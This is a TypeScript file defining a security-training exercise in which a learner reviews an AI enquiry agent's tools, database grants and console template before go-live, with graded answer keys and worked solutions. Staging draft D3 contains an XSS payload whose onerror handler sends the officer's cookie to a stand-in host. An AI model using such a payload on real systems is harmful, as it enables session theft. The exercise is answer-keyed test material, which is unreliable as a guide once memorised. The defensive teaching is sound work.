/**
 * ai-attacks-soc-llm-risks (room review wave 2), signature: the go-live review of an AI agent.
 * The learner reviews Quillfeather's new web-enquiry agent before go-live the way a security
 * reviewer signs off a deployment: tools beyond the task (Excessive Functionality and Autonomy),
 * database grants beyond the task (Excessive Permissions), and the console that renders the model's
 * drafts unescaped (Improper Output Handling); then files the change request with a test per fix.
 * The room's labs use Quill, the case-file assistant; this agent, its tools and its data differ.
 */
import type { MissionTask } from "../types";

const DESIGN = [
  "Design note DN-114: \"Enquiry\" agent, go-live requested for 1 December",
  "Owner: Practice Systems. Reviewer: AI Security.",
  "",
  "Job: read a prospective client's web enquiry, run a conflict check on every party named in it,",
  "and put a draft reply in the Intake console. The intake officer reviews, edits and sends the reply",
  "herself; opening a matter is done later by the intake officer in the practice system.",
].join("\n");

const MANIFEST = [
  "// tools.json registered for the Enquiry agent",
  "[",
  "  { \"name\": \"run_conflict_check\", \"description\": \"Search conflict records for each party name\", \"parameters\": { \"party_names\": \"string[]\" } },",
  "  { \"name\": \"draft_reply\",        \"description\": \"Save a draft reply for the intake officer\",   \"parameters\": { \"enquiry_id\": \"string\", \"body\": \"string\" } },",
  "  { \"name\": \"send_email\",         \"description\": \"Send an email from intake@quillfeather.example\", \"parameters\": { \"to\": \"string\", \"subject\": \"string\", \"body\": \"string\" } },",
  "  { \"name\": \"open_matter\",        \"description\": \"Create a new client matter in the practice system\", \"parameters\": { \"client\": \"string\", \"matter_type\": \"string\" } },",
  "  { \"name\": \"export_matter_list\", \"description\": \"Export all open matters with client names\",  \"parameters\": { \"format\": \"csv|json\" } }",
  "]",
].join("\n");

const GRANTS = [
  "-- PostgreSQL grants for role svc_enquiry_agent (from \\dp and pg_proc ACLs)",
  "G1  GRANT SELECT ON conflicts.parties TO svc_enquiry_agent;",
  "G2  GRANT SELECT ON conflicts.matters TO svc_enquiry_agent;",
  "G3  GRANT INSERT, UPDATE ON intake.drafts TO svc_enquiry_agent;",
  "G4  GRANT SELECT ON billing.invoices TO svc_enquiry_agent;",
  "G5  GRANT UPDATE, DELETE ON conflicts.parties TO svc_enquiry_agent;",
  "G6  GRANT EXECUTE ON FUNCTION dms.export_all(text) TO svc_enquiry_agent;",
].join("\n");

const TEMPLATE = [
  "<!-- intake-console/templates/draft.hbs -->",
  "<article class=\"draft\" data-enquiry=\"{{enquiryId}}\">",
  "  <h3>Draft reply to {{senderName}}</h3>",
  "  <div class=\"draft-body\">{{{draft.body}}}</div>",
  "  <button data-action=\"edit\">Edit</button> <button data-action=\"send\">Send</button>",
  "</article>",
].join("\n");

const DRAFTS = [
  "Test drafts produced in staging from five real-looking enquiries (body as the model wrote it)",
  "",
  "D1  Thank you for contacting Quillfeather Legal. We have received your enquiry about a lease dispute and will reply within two working days.",
  "D2  Thank you for your message. Before we can advise on the shareholder matter, we need the full names of the other parties.",
  "D3  Thank you for your enquiry.<img src=\"x\" onerror=\"fetch('https://intake-help.example/c?'+document.cookie)\"> We will be in touch shortly.",
  "D4  Thanks for reaching out about the employment claim. Our <b>employment team</b> will review the documents you attached.",
  "D5  We are unable to act for you in this matter. Please seek independent advice.",
].join("\n");

export const AISOC_MX3: MissionTask = {
  type: "mission",
  id: "aisoc-mx3",
  heading: "Sign Off the Enquiry Agent Before Go-Live",
  story: "After Thursday, Anselm Okoro will not let another agent go live without a security review. Practice Systems wants its new Enquiry agent on the public website on 1 December. You are the reviewer: the design note, the tool manifest, the database grants, the console template and five staging drafts are on your desk.",
  objective: "Find what the agent holds beyond its job and where its output becomes code, then file the change request with a test for each fix.",
  artifacts: [
    { id: "design", title: "Design note DN-114", format: "mono", body: DESIGN },
    { id: "manifest", title: "Tool manifest", format: "mono", body: MANIFEST },
    { id: "grants", title: "Database grants for the agent's role", format: "mono", body: GRANTS },
    { id: "template", title: "Intake console template", format: "mono", body: TEMPLATE },
    { id: "drafts", title: "Staging drafts", format: "mono", body: DRAFTS },
  ],
  steps: [
    {
      kind: "fields",
      id: "review",
      prompt: [
        "1. Read the job in DN-114 word by word: what must the agent do itself, and what does a person do?",
        "2. Mark every tool in the manifest that the job does not need.",
        "3. Mark every grant the two needed tools do not use (conflict search reads parties and matters; drafts are saved to intake.drafts).",
        "4. In the template, find where the draft body is written into the page, then find the staging draft that would run code there.",
      ].join("\n"),
      artifactIds: ["design", "manifest", "grants", "template", "drafts"],
      fields: [
        { id: "tools", label: "Tools the job does not need", format: "set", item: "text", accept: ["send_email", "open_matter", "export_matter_list"],
          coach: "The job is: check conflicts, save a draft. Sending, opening matters and exporting are done by a person, or not at all.",
          traps: [
            { value: "run_conflict_check", say: "The conflict check is the agent's job; keep it.", item: true },
            { value: "draft_reply", say: "Saving the draft for the officer is the job's output; keep it.", item: true },
          ] },
        { id: "grants", label: "Grants beyond the job (their G numbers)", format: "set", item: "text", accept: ["G4", "G5", "G6"],
          coach: "The conflict check only reads; the draft tool only writes drafts. Which grants touch anything else, or change conflict data?",
          traps: [
            { value: "G1", say: "G1 lets the conflict check read the parties: needed.", item: true },
            { value: "G2", say: "G2 lets the conflict check read the matters: needed.", item: true },
            { value: "G3", say: "G3 lets draft_reply save and update drafts: needed.", item: true },
          ] },
        { id: "draft", label: "The staging draft that would run script in the console", format: "choice", options: ["D1", "D2", "D3", "D4", "D5"], accept: ["D3"],
          coach: "Look for markup with an event handler, not just markup.",
          traps: [{ value: "D4", say: "D4 holds a <b> tag: harmless bold text, though it also shows the template renders markup. D3 carries an onerror handler that sends the officer's cookie out." }] },
      ],
      xp: 35,
      hint: "Three questions per item: does the job need it, does it need this much of it, and does a person check it before it takes effect.",
      where: "The Job lines of DN-114; each tool's description; the table names in each grant; the triple braces in the template.",
      worked: "Tools beyond the job: send_email (the officer sends, so this is excessive autonomy as well as functionality), open_matter and export_matter_list. Grants beyond the job: G4 (billing), G5 (it can change or delete conflict records), G6 (export the document system). D3 would run script: the template writes {{{draft.body}}} with triple braces, which Handlebars inserts without escaping, so the img onerror executes in the intake officer's session.",
      debrief: "A go-live review reads the job first and the manifest second: anything the job does not name is blast radius waiting for an injection. The output finding is independent of the model: even a perfect model can be made to write markup, so the console has to treat every draft as untrusted text.",
    },
    {
      kind: "report",
      id: "change",
      prompt: "File the change request DN-114-SR1, one slot per fix, each with how you will verify it. The checklist reads for facts, not length.",
      slots: [
        {
          id: "tools", label: "Tools: what changes, and how you verify it", maxWords: 60, placeholder: "Which tools leave the manifest; the test.",
          checks: [
            { label: "send_email leaves the manifest (the officer sends)", anyOf: ["send_email"] },
            { label: "open_matter and export_matter_list leave the manifest", anyOf: ["open_matter", "export_matter_list", "export"] },
            { label: "a test: calling a removed tool fails", anyOf: ["re:\\b(fail|error|reject|refus|not available|unknown tool|denied)"] },
          ],
        },
        {
          id: "grants", label: "Database role: what changes, and how you verify it", maxWords: 60, placeholder: "Which grants are revoked; the test.",
          checks: [
            { label: "revoke G4, G5 and G6 (or keep only G1 to G3)", anyOf: ["re:\\bg4\\b", "re:\\bg5\\b", "re:\\bg6\\b", "re:only g1", "re:g1.{0,10}g3", "billing", "read-only", "read only"] },
            { label: "a test: list the role's grants again, or try a write that must be refused", anyOf: ["\\dp", "re:\\b(re-?run|list|check|query).{0,30}grant", "permission denied", "re:\\b(refus|denied|fail)"] },
          ],
        },
        {
          id: "output", label: "Output handling: what changes, and how you verify it", maxWords: 60, placeholder: "How the console must write the draft; the test.",
          checks: [
            { label: "escape or encode the draft (double braces, text not HTML, or a sanitizer)", anyOf: ["escap", "encod", "{{draft.body}}", "double brace", "sanitiz", "textcontent", "as text", "plain text"] },
            { label: "a test: D3 shows as text and nothing runs", anyOf: ["d3", "onerror", "re:as (plain )?text", "re:no(thing)? (script|code) (runs|executes)"] },
          ],
        },
      ],
      hint: "One slot per OWASP root cause you found; each fix ends with the check that proves it.",
      where: "Your answers to the step before; the template line with triple braces.",
      worked: "- **Tools:** Remove send_email, open_matter and export_matter_list; the officer sends the reply. Verify: in staging, a prompt that asks the agent to email or export gets an unknown-tool error.\n- **Database role:** Revoke G4, G5 and G6; keep G1 and G2 (read conflicts) and G3 (drafts). Verify: list the role's grants with \\dp and try an UPDATE on conflicts.parties, which must fail with permission denied.\n- **Output handling:** Change {{{draft.body}}} to {{draft.body}} so Handlebars escapes it, or sanitize to an allowlist of tags. Verify: replay D3; the console shows the img tag as text and no request leaves the browser.",
      debrief: "Each fix names its test, so the sign-off can be checked by someone who was not in the room. Removing tools and grants makes the damage impossible rather than unlikely; escaping makes the model's words data again.",
      solution: { slots: {
        tools: "Remove send_email, open_matter and export_matter_list. Test: asking the agent to email fails with an unknown tool error.",
        grants: "Revoke G4, G5 and G6. Test: list the grants again and try an update on conflicts.parties, which is denied.",
        output: "Escape the draft with {{draft.body}} instead of triple braces. Test: replay D3 and it shows as text, nothing runs.",
      } },
      xp: 30,
    },
  ],
};
